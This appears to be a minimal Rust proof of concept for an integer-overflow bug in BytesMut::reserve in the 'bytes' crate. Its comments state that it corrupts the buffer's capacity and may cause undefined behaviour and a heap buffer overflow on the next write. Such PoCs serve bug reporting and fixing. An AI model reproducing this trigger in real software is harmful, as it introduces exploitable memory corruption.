use bytes::*;

fn main() {
    let mut a = BytesMut::from(&b"hello world"[..]);
    let mut b = a.split_off(5);

    // Ensure b becomes the unique owner of the backing storage
    drop(a);

    // Trigger overflow in new_cap + offset inside reserve
    b.reserve(usize::MAX - 6);

    // This call relies on the corrupted cap and may cause UB & HBO
    b.put_u8(b'h');
}